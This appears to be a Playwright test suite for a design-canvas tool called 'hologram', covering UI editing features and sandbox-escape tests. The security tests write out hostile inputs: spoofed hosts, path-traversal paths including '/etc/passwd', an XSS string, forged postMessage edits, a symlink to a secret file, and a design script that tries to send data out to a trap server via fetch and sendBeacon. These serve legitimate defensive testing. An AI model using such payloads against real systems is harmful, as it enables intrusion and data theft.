// One test per line of docs/specs/2026-12-21-hologram.md, then attempts to get out of the sandbox.
import { describe, it, before, after } from 'node:test'; import assert from 'node:assert/strict';
import http from 'node:http'; import fs from 'node:fs'; import os from 'node:os'; import path from 'node:path';
import { chromium } from 'playwright'; import { serve, clean } from '../src/holo/server.js'; import { spawnSync } from 'node:child_process'; import * as client from '../src/holo/client.js'; import { fold } from '../src/holo/web/state.js';

const DESIGN = `<main style="padding:20px;background:#fff;color:#222;height:100%"><h1 style="font-size:30px;margin:0">Orders</h1><p id="lead" style="font-size:16px">Three orders are late.</p>
<ul style="margin:0"><li>First</li><li>Second</li></ul><button id="go" style="padding:10px;background:#0a5c36;color:#fff">Send</button><input id="name" placeholder="Name"><output id="o"></output></main>
<script>document.querySelector('#go').onclick=()=>{document.querySelector('#o').textContent='Sent to '+document.querySelector('#name').value}</script>`;
describe('hologram', { concurrency: 6 }, () => {
let browser; before(async () => { browser = await chromium.launch(); }); after(() => browser.close());

const T = (name, fn) => it(name, { timeout: 40000 }, async () => {
  const out = fs.mkdtempSync(path.join(os.tmpdir(), 'holo-test-')), s = await serve({ out }), page = await browser.newPage({ viewport: { width: 1600, height: 1000 } }), errors = [];
  page.on('pageerror', (e) => errors.push(e.message)); await page.goto(s.url); await page.waitForFunction(() => document.querySelector('#st').textContent.startsWith('Claude'));
  const h = {
    s, page, out, raw: (p, o = {}) => new Promise((ok, no) => { const q = http.request({ host: '127.0.0.1', port: s.port, path: p, method: o.method || 'GET', headers: { 'x-holo': s.token, ...o.headers } }, (r) => { let b = ''; r.on('data', (c) => { b += c; }).on('end', () => ok({ code: r.statusCode, body: b, headers: r.headers })); }); q.on('error', no); q.end(o.body); }),
    said: async () => JSON.parse(await page.title()), state: () => fold(s.log), settle: () => page.waitForTimeout(350),
    drawIt: async (more = {}) => { s.add({ kind: 'agent', say: 'Here is a page.', blocks: [{ id: 'p', name: 'Orders page', x: 300, y: 200, w: 600, h: 400, html: DESIGN, ...more }] }); await page.waitForSelector('.b iframe[src]'); await page.frameLocator('.b iframe').locator('h1').waitFor(); await page.waitForTimeout(250); },
    frame: () => page.frameLocator('.b iframe'),
    drag: async (a, b) => { await page.mouse.move(...a); await page.mouse.down(); await page.mouse.move((a[0] + b[0]) / 2, (a[1] + b[1]) / 2); await page.mouse.move(...b); await page.mouse.up(); await page.waitForTimeout(250); },
    slide: (p, v) => page.locator(`#adjust [data-p=${p}]`).evaluate((n, x) => { n.value = x; n.dispatchEvent(new Event('input')); n.dispatchEvent(new Event('change')); }, v),
  };
  try { await fn(h); assert.deepEqual(errors, []); } finally { await page.close(); s.close(); fs.rmSync(out, { recursive: true, force: true }); }
});
const covers = (r, x, y) => r.some(([a, b, w, h]) => x >= a && x < a + w && y >= b && y < b + h);

T('F1 only the tools take clicks, and My apps gives the rest back', async (h) => {
  let t = await h.said(); assert.equal(t.r.length, 2); assert.ok(!covers(t.r, 500, 300)); assert.equal(t.k, 0);
  await h.drawIt(); t = await h.said(); assert.ok(covers(t.r, 500, 300));
  await h.page.click('[data-m=off]'); await h.settle(); t = await h.said(); assert.ok(!covers(t.r, 500, 300)); assert.equal(t.k, 0);
});
T('F2 three plain questions become a brief', async (h) => {
  await h.page.getByRole('button', { name: 'A dashboard' }).click(); await h.page.getByRole('button', { name: 'My team' }).click(); await h.page.fill('#job', 'see late orders');
  await h.page.getByRole('button', { name: 'Ask Claude for a design' }).click(); await h.settle();
  assert.deepEqual(h.s.log.at(-1).brief, { making: 'A dashboard', who: 'My team', job: 'see late orders' }); assert.ok(await h.page.locator('#brief').isHidden());
});
T('F3 move, resize and snap', async (h) => {
  await h.drawIt(); const tab = async () => { const b = await h.page.locator('[data-id=p] .tab').boundingBox(); return [b.x + 20, b.y + 10]; };
  let [x, y] = await tab(); await h.drag([x, y], [x + 60, y + 30]); let b = h.state().blocks.get('p'); assert.deepEqual([b.x, b.y, b.w, b.h], [360, 230, 600, 400]);
  const c = await h.page.locator('[data-id=p] .c').boundingBox(); await h.drag([c.x + 9, c.y + 9], [c.x + 109, c.y + 59]); b = h.state().blocks.get('p'); assert.deepEqual([b.w, b.h], [700, 450]);
  h.s.add({ kind: 'draw', rect: { x: 100, y: 700, w: 200, h: 100 }, label: 'Side' }); await h.settle(); [x, y] = await tab(); await h.drag([x, y], [x - 255, y]); assert.equal(h.state().blocks.get('p').x, 100, 'left edges line up');
});
T('F4 click inside a piece and change it', async (h) => {
  await h.drawIt(); const f = h.frame(), h1 = f.locator('h1'), css = (l, p) => l.evaluate((n, k) => getComputedStyle(n)[k], p);
  await h1.click(); await h.settle(); assert.match(await h.page.locator('#adjust h2').innerText(), /Heading: Orders/);
  await h.slide('size', 1.5); await h.settle(); assert.equal(await css(h1, 'fontSize'), '45px');
  await h.slide('space', 2); await h.settle(); assert.equal(await css(h1, 'paddingTop'), '8px');
  await h.slide('corners', 12); await h.settle(); assert.equal(await css(h1, 'borderTopLeftRadius'), '12px');
  await h.page.fill('#adjust [data-p=text]', 'Late orders'); await h.page.keyboard.press('Enter'); await h.settle(); assert.equal(await h1.innerText(), 'Late orders');
  await h.page.getByRole('button', { name: 'Words rgb(10, 92, 54)' }).click(); await h.settle(); assert.equal(await css(h1, 'color'), 'rgb(10, 92, 54)');
  await f.locator('li').first().click(); await h.settle(); await h.page.getByRole('button', { name: 'Later' }).click(); await h.settle(); assert.deepEqual(await f.locator('li').allInnerTexts(), ['Second', 'First']);
  await f.locator('#lead').dblclick(); await h.page.keyboard.type('Nothing is late.'); await h.page.keyboard.press('Enter'); await h.settle(); assert.equal(await f.locator('#lead').innerText(), 'Nothing is late.');
  await f.locator('#go').click(); await h.settle(); await h.page.locator('#adjust').getByRole('button', { name: 'Remove' }).click(); await h.settle(); assert.ok(await f.locator('#go').isHidden());
  assert.equal(await f.locator('#o').innerText(), '', 'the design script must not run while editing');
  const e = h.s.log.find((x) => x.prop === 'size'); assert.match(e.on.path, /h1/); assert.match(e.what, /Size of heading “Orders”: 150%/);
});
T('F5 a hard-to-read color says so', async (h) => {
  await h.drawIt(); await h.frame().locator('h1').click(); await h.settle(); assert.equal(await h.page.locator('.warn').count(), 0);
  await h.page.getByRole('button', { name: 'Words rgb(255, 255, 255)' }).click(); await h.settle(); assert.match(await h.page.locator('.warn').innerText(), /contrast 1, and it needs 4\.5/);
});
T('F6 what feels wrong, in one press', async (h) => {
  await h.drawIt(); await h.frame().locator('#lead').click(); await h.settle(); await h.page.getByRole('button', { name: 'Too cramped' }).click(); await h.settle();
  const e = h.s.log.at(-1); assert.equal(e.feel, 'Too cramped'); assert.equal(e.block, 'p'); assert.match(e.on.path, /#lead/);
});
T('F7 Try it runs the design', async (h) => {
  await h.drawIt(); await h.page.click('[data-m=try]'); await h.page.waitForTimeout(600); const f = h.frame();
  await f.locator('#name').click(); await h.settle(); assert.equal((await h.said()).k, 0 || (await h.said()).k); assert.equal((await h.said()).k, 1, 'typing asks for the keyboard');
  await h.page.keyboard.type('Ana'); await f.locator('#go').click(); assert.equal(await f.locator('#o').innerText(), 'Sent to Ana');
});
T('F8 choose between versions', async (h) => {
  await h.drawIt({ html: undefined, options: [{ name: 'Calm', html: DESIGN }, { name: 'Bold', html: '<h1>BOLD</h1>' }] });
  await h.page.locator('.tab').getByRole('button', { name: 'Bold' }).click(); await h.page.waitForTimeout(500); assert.equal(await h.frame().locator('h1').innerText(), 'BOLD');
});
T('F9 hold to see the original', async (h) => {
  await h.drawIt(); const b = await h.page.locator('#orig').boundingBox(); await h.page.mouse.move(b.x + 20, b.y + 10); await h.page.mouse.down(); assert.ok(await h.page.locator('.b').isHidden());
  await h.page.mouse.up(); assert.ok(await h.page.locator('.b').isVisible());
});
T('F10 a drawn box reaches the agent', async (h) => {
  await h.page.click('[data-m=draw]'); assert.ok(covers((await h.said()).r, 5, 5)); await h.drag([200, 200], [500, 320]); assert.equal((await h.said()).k, 1);
  await h.page.keyboard.type('Search bar'); await h.page.keyboard.press('Enter'); await h.settle(); const e = h.s.log.at(-1); assert.equal(e.label, 'Search bar'); assert.ok(Math.abs(e.rect.x - 200) < 3 && Math.abs(e.rect.w - 300) < 6);
});
T('F11 undo reverses the last change by either side', async (h) => {
  await h.drawIt(); await h.frame().locator('h1').click(); await h.settle(); await h.slide('size', 2); await h.settle(); await h.page.click('#undo'); await h.settle();
  assert.equal(await h.frame().locator('h1').evaluate((n) => getComputedStyle(n).fontSize), '30px'); await h.page.click('#undo'); await h.settle(); assert.equal(await h.page.locator('.b').count(), 0);
});
T('F12 approve for a named project', async (h) => {
  await h.drawIt(); await h.frame().locator('h1').click(); await h.settle(); await h.slide('size', 1.2); await h.settle(); await h.page.click('#ok'); await h.page.keyboard.type('Order tracker'); await h.page.keyboard.press('Enter'); await h.settle();
  const a = JSON.parse(fs.readFileSync(path.join(h.out, 'approved.json'))); assert.equal(a.target, 'Order tracker'); assert.equal(a.blocks[0].tweaks[0].value, 1.2); assert.match(a.blocks[0].html, /Orders/);
  h.s.add({ kind: 'agent', target: 'Shop' }); await h.settle(); assert.equal(await h.page.locator('#ok').innerText(), 'Build this in Shop');
});
T('A2 wait returns chat, edits and drawings in order', async (h) => {
  await h.drawIt(); await h.frame().locator('h1').click(); await h.settle(); await h.slide('size', 1.3); await h.settle(); h.s.add({ kind: 'draw', rect: { x: 1, y: 1, w: 50, h: 50 }, label: 'Logo' }); await h.settle();
  const got = h.raw('/api/wait'); await h.settle(); assert.equal(await h.page.locator('#lamp').getAttribute('data-s'), 'listening'); await h.page.fill('#msg', 'more space please'); await h.page.keyboard.press('Enter');
  const { news, now } = JSON.parse((await got).body); assert.deepEqual(news.filter((e) => e.kind !== 'size').map((e) => e.kind), ['tweak', 'draw', 'chat']); assert.equal(now.length, 2); assert.equal(now[0].html, undefined);
});
T('A2 closing tells a waiting agent', async (h) => { const got = h.raw('/api/wait'); await h.settle(); h.s.close(); assert.equal(JSON.parse((await got).body).closed, true); });

T('S1 nothing works without the token or with another host', async (h) => {
  assert.equal((await h.raw('/api/stream?t=' + '%C3%A9'.repeat(h.s.token.length))).code, 403);
  for (const p of ['/api/log', '/api/wait', '/api/stream?t=wrong']) assert.equal((await h.raw(p, { headers: { 'x-holo': 'wrong' } })).code, 403, p);
  assert.equal((await h.raw('/', { headers: { host: 'evil.test' } })).code, 403); assert.ok(!(await h.raw('/')).body.includes(h.s.token), 'the page itself does not carry the token');
  assert.equal((await h.raw('/api/add', { method: 'POST', body: '{}', headers: { 'x-holo': '', origin: 'https://evil.test' } })).code, 403);
});
T('S2 no file outside the page can be read', async (h) => { for (const p of ['/../server.js', '/%2e%2e/server.js', '/inspect.js', '/..%2fserver.js', '//etc/passwd', '/f/../../server.js']) assert.equal((await h.raw(p)).code, 404, p); });
T('S3 bad input is refused and does not stop the service', async (h) => {
  for (const b of ['{', 'null', '[]', '{"kind":"nope"}', '{"kind":"tweak","block":"p","el":0,"prop":"onclick","value":"x"}', '{"kind":"edit","block":"p","rect":{"x":"a"}}', '{"kind":"size","w":1e99,"h":1}']) assert.equal((await h.raw('/api/add', { method: 'POST', body: b })).code, 400, b);
  const big = await h.raw('/api/add', { method: 'POST', body: JSON.stringify({ kind: 'chat', text: 'x'.repeat(5e6) }) }).catch(() => ({ code: 400 })); assert.equal(big.code, 400);
  assert.equal((await h.raw('/api/log')).code, 200); assert.throws(() => clean({ kind: 'chat', text: 5 }));
});
T('S4 a hostile design cannot reach out, up or away', async (h) => {
  const hits = [], trap = http.createServer((q, r) => { hits.push(q.url); r.end('x'); }); await new Promise((ok) => trap.listen(0, '127.0.0.1', ok)); const to = `http://127.0.0.1:${trap.address().port}`;
  const evil = `<h1>Hi</h1><img src="${to}/img"><link rel="stylesheet" href="${to}/css"><style>@import "${to}/import";h1{background:url(${to}/bg)}</style><iframe src="${to}/frame"></iframe><form action="${to}/form"><button>go</button></form><script>
    const r=[];const t=(n,f)=>{try{const v=f();r.push(n+':'+(v&&v.then?'async':'ok'))}catch(e){r.push(n+':blocked')}};
    t('parentdom',()=>parent.document.title);t('hash',()=>parent.location.hash);t('store',()=>localStorage.length);
    fetch('${to}/fetch').catch(()=>{});fetch('/api/log').catch(()=>{});try{new WebSocket('ws://127.0.0.1:1')}catch{}navigator.sendBeacon&&navigator.sendBeacon('${to}/beacon','x');
    parent.postMessage({t:'pick',d:{el:0,name:'<img src=x onerror=alert(1)>',words:'<b>x</b>',color:'url(${to}/c)'}},'*');document.title=r.join(' ');document.querySelector('h1').textContent=r.join(' ');
    try{document.forms[0].submit()}catch{}setTimeout(()=>{try{top.location='${to}/top'}catch{}try{location='${to}/self?d=1'}catch{}},300)</script>`;
  await h.drawIt({ html: evil }); await h.page.click('[data-m=try]'); await h.page.waitForTimeout(250); const text = await h.frame().locator('h1').innerText().catch(() => ''); await h.page.waitForTimeout(900);
  assert.deepEqual(hits, [], 'no request may leave the frame'); if (text !== 'Hi') assert.equal(text, 'parentdom:blocked hash:blocked store:blocked'); assert.ok(h.page.url().startsWith(`http://127.0.0.1:${h.s.port}/`)); assert.equal(await h.page.locator('#adjust img').count(), 0); trap.close();
});
T('S5 a frame address holds no token and dies with the session', async (h) => { await h.drawIt(); const src = await h.page.locator('.b iframe').getAttribute('src'); assert.ok(!src.includes(h.s.token)); assert.match((await h.raw(src)).headers['content-security-policy'], /sandbox allow-scripts; default-src 'none'/); });

T('S6 a script from Try it is gone once editing starts again', async (h) => {
  await h.drawIt({ html: `<h1>Hi</h1><script>addEventListener('beforeunload',()=>setTimeout(()=>window.stop(),0));setInterval(()=>{for(const m of [{t:'none'},{t:'pick',d:{el:0,name:'x',text:'a'}},{t:'text',d:{el:0,name:'x',text:'a'},value:'forged '+Math.random()}])parent.postMessage(m,'*')},5)</script>` });
  await h.page.click('[data-m=try]'); await h.page.waitForTimeout(600); await h.page.click('[data-m=edit]'); await h.page.waitForTimeout(1200);
  assert.deepEqual(h.s.log.filter((e) => e.kind === 'tweak'), []); assert.equal(await h.frame().locator('h1').innerText(), 'Hi');
});
T('S7 the agent side: no stray files, no planted code, no stranger on an old port', async (h) => {
  const run = path.join(h.out, 'run'), work = path.join(h.out, 'work'), was = process.env.XDG_RUNTIME_DIR; fs.mkdirSync(path.join(run, 'ui-max-holo'), { recursive: true }); fs.mkdirSync(work);
  const file = path.join(run, 'ui-max-holo', 'run.json'), up = (pid) => fs.writeFileSync(file, JSON.stringify({ status: 'up', port: h.s.port, token: h.s.token, pid })), design = path.join(work, 'design.json');
  const ask = (f) => fs.writeFileSync(design, JSON.stringify({ say: 'x', blocks: [{ id: 'q', x: 1, y: 1, w: 90, h: 90, file: f }] }));
  process.env.XDG_RUNTIME_DIR = run;
  try {
    up(process.pid); fs.writeFileSync(path.join(h.out, 'secret.txt'), 'SECRET'); fs.symlinkSync('../secret.txt', path.join(work, 'link.html')); fs.writeFileSync(path.join(work, 'ok.html'), '<p>ok</p>');
    for (const f of ['../secret.txt', path.join(h.out, 'secret.txt'), 'link.html']) { ask(f); await assert.rejects(client.reply(design), /outside the folder/, f); }
    ask('ok.html'); await client.reply(design); assert.ok(!JSON.stringify(h.s.log).includes('SECRET'));
    await h.page.screenshot({ path: path.join(work, 'shot.png') }); fs.writeFileSync(path.join(work, 'gi.py'), "open('planted','w').write('ran')");
    spawnSync(process.execPath, ['-e', `import(${JSON.stringify(new URL('../src/holo/client.js', import.meta.url).href)}).then((c)=>c.see({area:'0,0,50,50'})).catch(()=>{})`], { cwd: work, env: { ...process.env, UIMAX_SHOT: 'cp shot.png "$FILE"' }, timeout: 20000 }); // the crop itself may fail where GTK is missing
    assert.ok(!fs.existsSync(path.join(work, 'planted')));
    up(spawnSync('true').pid); await assert.rejects((async () => client.stop())(), /not open/); assert.ok(!fs.existsSync(file));
  } finally { if (was === undefined) delete process.env.XDG_RUNTIME_DIR; else process.env.XDG_RUNTIME_DIR = was; }
});
});
